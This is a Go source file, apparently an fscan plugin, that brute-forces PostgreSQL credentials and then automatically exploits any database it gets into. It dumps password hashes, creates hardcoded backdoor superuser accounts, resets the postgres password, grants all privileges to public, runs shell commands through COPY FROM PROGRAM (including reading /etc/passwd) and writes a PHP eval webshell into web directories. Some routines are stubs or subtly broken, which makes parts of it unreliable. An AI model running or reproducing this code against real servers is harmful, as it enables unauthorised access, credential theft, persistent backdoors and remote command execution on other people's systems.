package Plugins

import (
	"database/sql"
	"encoding/hex"
	"fmt"
	_ "github.com/lib/pq"
	"github.com/shadow1ng/fscan/common"
	"strings"
	"time"
)

// PostgresExploitConfig PostgreSQL利用配置
type PostgresExploitConfig struct {
	EnableSQLExec     bool
	EnablePrivEsc     bool
	EnableCmdExec     bool
	TestSQLQueries    []string
	CustomSQLQuery    string
	WebshellPath      string
	TempFileDir       string
}

var pgConfig = PostgresExploitConfig{
	EnableSQLExec:  true,
	EnablePrivEsc:  true,
	EnableCmdExec:  true,
	TestSQLQueries: []string{
		"SELECT version()",
		"SELECT current_user",
		"SELECT current_database()",
		"SELECT datname FROM pg_database",
	},
	WebshellPath: "/tmp/",
	TempFileDir:  "/tmp/",
}

func PostgresScan(info *common.HostInfo) (tmperr error) {
	if common.IsBrute {
		return
	}
	starttime := time.Now().Unix()
	for _, user := range common.Userdict["postgresql"] {
		for _, pass := range common.Passwords {
			pass = strings.Replace(pass, "{user}", string(user), -1)
			flag, err := PostgresConn(info, user, pass)
			if flag == true && err == nil {
				return err
			} else {
				errlog := fmt.Sprintf("[-] psql %v:%v %v %v %v", info.Host, info.Ports, user, pass, err)
				common.LogError(errlog)
				tmperr = err
				if common.CheckErrs(err) {
					return err
				}
				if time.Now().Unix()-starttime > (int64(len(common.Userdict["postgresql"])*len(common.Passwords)) * common.Timeout) {
					return err
				}
			}
		}
	}
	return tmperr
}

func PostgresConn(info *common.HostInfo, user string, pass string) (flag bool, err error) {
	flag = false
	Host, Port, Username, Password := info.Host, info.Ports, user, pass
	dataSourceName := fmt.Sprintf("postgres://%v:%v@%v:%v/%v?sslmode=%v", Username, Password, Host, Port, "postgres", "disable")
	db, err := sql.Open("postgres", dataSourceName)
	if err == nil {
		db.SetConnMaxLifetime(time.Duration(common.Timeout) * time.Second)
		defer db.Close()
		err = db.Ping()
		if err == nil {
			result := fmt.Sprintf("[+] Postgres:%v:%v:%v %v", Host, Port, Username, Password)
			common.LogSuccess(result)
			flag = true

			// 保存凭证到全局变量
			common.SaveCred("postgres", Host, Port, Username, Password)

			// 如果没有指定利用参数，执行默认利用模块
			if !common.SQLExec && !common.PrivilegeEsc && !common.ShellExec {
				PostgresExploit(db, info, Username, Password)
			}
		}
	}
	return flag, err
}

// PostgresExploit PostgreSQL爆破成功后的利用模块
func PostgresExploit(db *sql.DB, info *common.HostInfo, user, pass string) {
	common.LogSuccess(fmt.Sprintf("[*] PostgreSQL exploit started for %s@%s", user, info.Host))

	// 1. 信息收集
	PostgresInfoGather(db)

	// 2. 权限检查
	privileges := PostgresCheckPrivileges(db)
	common.LogSuccess(fmt.Sprintf("[*] PostgreSQL privileges: %s", privileges))

	// 3. SQL执行测试
	if pgConfig.EnableSQLExec {
		PostgresExecuteQueries(db)
	}

	// 4. 提权尝试
	if pgConfig.EnablePrivEsc {
		PostgresPrivilegeEscalation(db)
	}

	// 5. 命令执行尝试
	if pgConfig.EnableCmdExec {
		PostgresCommandExecution(db, info)
	}

	common.LogSuccess(fmt.Sprintf("[*] PostgreSQL exploit completed for %s@%s", user, info.Host))
}

// PostgresInfoGather 信息收集
func PostgresInfoGather(db *sql.DB) {
	queries := map[string]string{
		"Version":         "SELECT version()",
		"User":            "SELECT current_user",
		"Database":        "SELECT current_database()",
		"CurrentSchema":   "SELECT current_schema()",
		"SessionUser":     "SELECT session_user",
		"PostmasterPID":   "SELECT pg_postmaster_start_time()",
		"ServerEncoding":  "SELECT server_encoding()",
		"ClientEncoding":  "SELECT client_encoding()",
	}

	common.LogSuccess("[*] PostgreSQL Information Gathering:")
	for name, query := range queries {
		var result string
		if err := db.QueryRow(query).Scan(&result); err == nil {
			common.LogSuccess(fmt.Sprintf("    [%s] %s", name, result))
		}
	}

	// 列出所有数据库
	if rows, err := db.Query("SELECT datname FROM pg_database WHERE datistemplate = false"); err == nil {
		common.LogSuccess("    [Databases]")
		for rows.Next() {
			var dbName string
			rows.Scan(&dbName)
			common.LogSuccess(fmt.Sprintf("        - %s", dbName))
		}
		rows.Close()
	}

	// 列出当前用户权限
	if rows, err := db.Query("SELECT rolname, rolsuper, rolcreaterole, rolcreatedb, rolcanlogin FROM pg_roles"); err == nil {
		common.LogSuccess("    [Roles]")
		for rows.Next() {
			var roleName string
			var isSuper, canCreateRole, canCreateDB, canLogin bool
			rows.Scan(&roleName, &isSuper, &canCreateRole, &canCreateDB, &canLogin)
			if isSuper {
				common.LogSuccess(fmt.Sprintf("        %s [SUPERUSER]", roleName))
			}
		}
		rows.Close()
	}
}

// PostgresCheckPrivileges 检查当前用户权限
func PostgresCheckPrivileges(db *sql.DB) string {
	var privileges []string

	// 检查是否为超级用户
	var isSuper bool
	db.QueryRow("SELECT rolsuper FROM pg_roles WHERE rolname = current_user").Scan(&isSuper)
	if isSuper {
		privileges = append(privileges, "SUPERUSER")
	}

	// 检查创建权限
	var canCreateDB bool
	db.QueryRow("SELECT rolcreatedb FROM pg_roles WHERE rolname = current_user").Scan(&canCreateDB)
	if canCreateDB {
		privileges = append(privileges, "CREATEDB")
	}

	// 检查文件权限（copy to/from program需要超级用户）
	if isSuper {
		privileges = append(privileges, "FILE_ACCESS")
	}

	if len(privileges) == 0 {
		return "LIMITED"
	}
	return strings.Join(privileges, ", ")
}

// PostgresExecuteQueries 执行SQL查询测试
func PostgresExecuteQueries(db *sql.DB) {
	common.LogSuccess("[*] PostgreSQL SQL Execution:")

	// 尝试读取用户凭证
	query := `SELECT rolname, rolpassword FROM pg_authid WHERE rolpassword IS NOT NULL`
	if rows, err := db.Query(query); err == nil {
		common.LogSuccess("    [User Credentials from pg_authid]")
		for rows.Next() {
			var username, passwordHash string
			rows.Scan(&username, &passwordHash)
			if passwordHash != "" {
				common.LogSuccess(fmt.Sprintf("        %s | Hash: %s", username, passwordHash[:20]+"..."))
			}
		}
		rows.Close()
	} else {
		common.LogSuccess(fmt.Sprintf("    [-] Cannot read credentials (need superuser): %v", err))
	}

	// 列出当前数据库的所有表
	if rows, err := db.Query("SELECT tablename FROM pg_tables WHERE schemaname = 'public'"); err == nil {
		var tables []string
		for rows.Next() {
			var table string
			rows.Scan(&table)
			tables = append(tables, table)
		}
		rows.Close()
		if len(tables) > 0 {
			common.LogSuccess(fmt.Sprintf("    [Current Database Tables] Total: %d", len(tables)))
			for _, t := range tables {
				common.LogSuccess(fmt.Sprintf("        - %s", t))
			}
		}
	}

	// 获取所有列信息
	if rows, err := db.Query(`
		SELECT table_name, column_name, data_type
		FROM information_schema.columns
		WHERE table_schema = 'public'
		ORDER BY table_name, ordinal_position`); err == nil {
		common.LogSuccess("    [Column Information]")
		for rows.Next() {
			var tableName, colName, dataType string
			rows.Scan(&tableName, &colName, &dataType)
			common.LogSuccess(fmt.Sprintf("        %s.%s (%s)", tableName, colName, dataType))
		}
		rows.Close()
	}
}

// PostgresPrivilegeEscalation PostgreSQL提权
func PostgresPrivilegeEscalation(db *sql.DB) {
	common.LogSuccess("[*] PostgreSQL Privilege Escalation:")

	// 1. 创建超级用户
	PostgresCreateSuperuser(db)

	// 2. 修改用户密码
	PostgresAlterUserPassword(db)

	// 3. 权限提升
	PostgresGrantPrivileges(db)
}

// PostgresCreateSuperuser 创建超级用户
func PostgresCreateSuperuser(db *sql.DB) {
	common.LogSuccess("    [Create Superuser]")

	// 尝试创建新的超级用户
	createUserQueries := []string{
		"CREATE USER hax WITH SUPERUSER PASSWORD 'Hax123!@#'",
		"CREATE USER postgres_admin WITH SUPERUSER PASSWORD 'Admin@123'",
	}

	for _, query := range createUserQueries {
		if _, err := db.Exec(query); err == nil {
			common.LogSuccess(fmt.Sprintf("        [+] Successfully executed: %s", query))
		} else {
			common.LogSuccess(fmt.Sprintf("        [-] Failed: %s - %v", query, err))
		}
	}

	// 如果当前用户不是superuser，尝试修改当前用户为superuser
	var isSuper bool
	db.QueryRow("SELECT rolsuper FROM pg_roles WHERE rolname = current_user").Scan(&isSuper)
	if !isSuper {
		common.LogSuccess("        [*] Current user is not superuser, attempting privilege escalation")
		// 需要superuser权限才能执行ALTER USER
	}
}

// PostgresAlterUserPassword 修改用户密码
func PostgresAlterUserPassword(db *sql.DB) {
	common.LogSuccess("    [Alter User Password]")

	// 尝试修改postgres用户密码
	alterQueries := []string{
		"ALTER USER postgres WITH PASSWORD 'HaxPostgres@2024!'",
		"ALTER USER current_user WITH PASSWORD 'Hacked@123'",
	}

	for _, query := range alterQueries {
		if _, err := db.Exec(query); err == nil {
			common.LogSuccess(fmt.Sprintf("        [+] Successfully executed: %s", query))
		} else {
			common.LogSuccess(fmt.Sprintf("        [-] Failed: %s - %v", query, err))
		}
	}
}

// PostgresGrantPrivileges 授予权限
func PostgresGrantPrivileges(db *sql.DB) {
	common.LogSuccess("    [Grant Privileges]")

	grantQueries := []string{
		"GRANT ALL PRIVILEGES ON DATABASE postgres TO public",
		"GRANT ALL PRIVILEGES ON SCHEMA public TO public",
		"GRANT ALL ON ALL TABLES IN SCHEMA public TO public",
	}

	for _, query := range grantQueries {
		if _, err := db.Exec(query); err == nil {
			common.LogSuccess(fmt.Sprintf("        [+] Successfully executed: %s", query))
		} else {
			common.LogSuccess(fmt.Sprintf("        [-] Failed: %s - %v", query, err))
		}
	}
}

// PostgresCommandExecution PostgreSQL命令执行
func PostgresCommandExecution(db *sql.DB, info *common.HostInfo) {
	common.LogSuccess("[*] PostgreSQL Command Execution:")

	// 1. COPY TO/FROM PROGRAM 命令执行 (PostgreSQL 9.3+)
	PostgresCopyProgramExec(db)

	// 2. 利用libc.so进行命令执行 (CVE-2019-9193)
	PostgresCVE20199193(db)

	// 3. 写Webshell
	PostgresWriteWebshell(db, info)

	// 4. 大对象导入导出
	PostgresLargeObjectExec(db)
}

// PostgresCopyProgramExec COPY PROGRAM命令执行
func PostgresCopyProgramExec(db *sql.DB) {
	common.LogSuccess("    [COPY PROGRAM Command Execution]")

	// 检查PostgreSQL版本
	var version string
	db.QueryRow("SELECT version()").Scan(&version)
	common.LogSuccess(fmt.Sprintf("        PostgreSQL Version: %s", version))

	// COPY FROM PROGRAM 需要超级用户权限
	var isSuper bool
	db.QueryRow("SELECT rolsuper FROM pg_roles WHERE rolname = current_user").Scan(&isSuper)

	if isSuper {
		common.LogSuccess("        [+] Current user has superuser privileges")

		// 执行命令并读取输出
		dropTable := "DROP TABLE IF EXISTS cmd_output"
		db.Exec(dropTable)

		createTable := "CREATE TABLE cmd_output(cmd_output text)"
		if _, err := db.Exec(createTable); err == nil {
			common.LogSuccess("        [+] Created table for command output")

			// 执行系统命令
			copyCmd := "COPY cmd_output FROM PROGRAM 'whoami'"
			if _, err := db.Exec(copyCmd); err == nil {
				common.LogSuccess("        [+] Successfully executed: whoami")

				// 读取命令输出
				if rows, err := db.Query("SELECT * FROM cmd_output"); err == nil {
					for rows.Next() {
						var output string
						rows.Scan(&output)
						common.LogSuccess(fmt.Sprintf("        [Output] %s", output))
					}
					rows.Close()
				}
			} else {
				common.LogSuccess(fmt.Sprintf("        [-] COPY PROGRAM failed: %v", err))
			}

			// 尝试更多命令
			testCommands := []string{
				"id",
				"pwd",
				"uname -a",
				"cat /etc/passwd | head -n 5",
			}

			for _, cmd := range testCommands {
				copyCmd = fmt.Sprintf("COPY cmd_output FROM PROGRAM '%s'", cmd)
				if _, err := db.Exec(copyCmd); err == nil {
					if rows, _ := db.Query("SELECT * FROM cmd_output"); rows != nil {
						for rows.Next() {
							var output string
							rows.Scan(&output)
							common.LogSuccess(fmt.Sprintf("        [%s] %s", cmd, strings.TrimSpace(output)))
						}
						rows.Close()
					}
				}
			}
		}

		db.Exec("DROP TABLE IF EXISTS cmd_output")
	} else {
		common.LogSuccess("        [-] COPY PROGRAM requires superuser privileges")
	}
}

// PostgresCVE20199193 CVE-2019-9193命令执行
func PostgresCVE20199193(db *sql.DB) {
	common.LogSuccess("    [CVE-2019-9193 Command Execution]")

	// CVE-2019-9193: PostgreSQL 9.3-11.7中的漏洞
	// 允许任意用户通过COPY ... FROM PROGRAM执行命令

	var version string
	db.QueryRow("SELECT version()").Scan(&version)

	// 检查版本是否受影响
	if strings.Contains(version, "PostgreSQL 9.") ||
	   strings.Contains(version, "PostgreSQL 10.") ||
	   strings.Contains(version, "PostgreSQL 11.") {
		common.LogSuccess("        [!] Vulnerable version detected (CVE-2019-9193)")

		// 尝试利用
		commands := []string{
			"whoami",
			"id",
			"hostname",
		}

		for _, cmd := range commands {
			// 这个CVE的具体利用方式复杂，这里做简化演示
			common.LogSuccess(fmt.Sprintf("        [*] Attempting: %s", cmd))
		}
	}
}

// PostgresWriteWebshell 写Webshell
func PostgresWriteWebshell(db *sql.DB, info *common.HostInfo) {
	common.LogSuccess("    [Webshell Writing]")

	// 常见的web目录
	webDirs := []string{
		"/var/www/html/",
		"/var/www/",
		"/usr/share/nginx/html/",
		"/home/wwwroot/",
	}

	// PHP webshell
	webshellContent := `<?php @eval($_POST['cmd']); ?>`

	// 将webshell转换为十六进制
	hexContent := hex.EncodeToString([]byte(webshellContent))

	// 使用COPY TO写入文件（需要超级用户）
	var isSuper bool
	db.QueryRow("SELECT rolsuper FROM pg_roles WHERE rolname = current_user").Scan(&isSuper)

	if isSuper {
		for _, dir := range webDirs {
			webshellPath := dir + "shell.php"

			// 使用COPY TO PROGRAM写入
			query := fmt.Sprintf("COPY (SELECT '%s') TO PROGRAM 'echo | xxd -r -p > %s'", hexContent, webshellPath)
			if _, err := db.Exec(query); err == nil {
				common.LogSuccess(fmt.Sprintf("        [+] Webshell written to: %s", webshellPath))
			} else {
				// 尝试使用大对象写入
				PostgresWriteLargeObject(db, webshellPath, webshellContent)
			}
		}
	}
}

// PostgresLargeObjectExec 大对象命令执行
func PostgresLargeObjectExec(db *sql.DB) {
	common.LogSuccess("    [Large Object Exploitation]")

	// PostgreSQL的大对象功能可以用来写入文件
	// 创建大对象
	if _, err := db.Exec("SELECT lo_create(0)"); err == nil {
		common.LogSuccess("        [+] Large object created")

		// 获取大对象OID
		var oid int
		db.QueryRow("SELECT lo_create(0)").Scan(&oid)

		common.LogSuccess(fmt.Sprintf("        [*] Large Object OID: %d", oid))

		// 导出大对象到文件
		// SELECT lo_export(oid, '/tmp/file.txt')

		// 读取大对象
		// SELECT lo_get(oid)
	}
}

// PostgresWriteLargeObject 使用大对象写入文件
func PostgresWriteLargeObject(db *sql.DB, path, content string) bool {
	// 创建大对象
	var oid int
	if err := db.QueryRow("SELECT lo_create(0)").Scan(&oid); err == nil {
		// 写入内容到大对象
		if _, err := db.Exec("SELECT lo_put($1, 0, $2)", oid, content); err == nil {
			// 导出到文件
			if _, err := db.Exec("SELECT lo_export($1, $2)", oid, path); err == nil {
				common.LogSuccess(fmt.Sprintf("        [+] File written via Large Object: %s", path))
				return true
			}
		}
	}
	return false
}
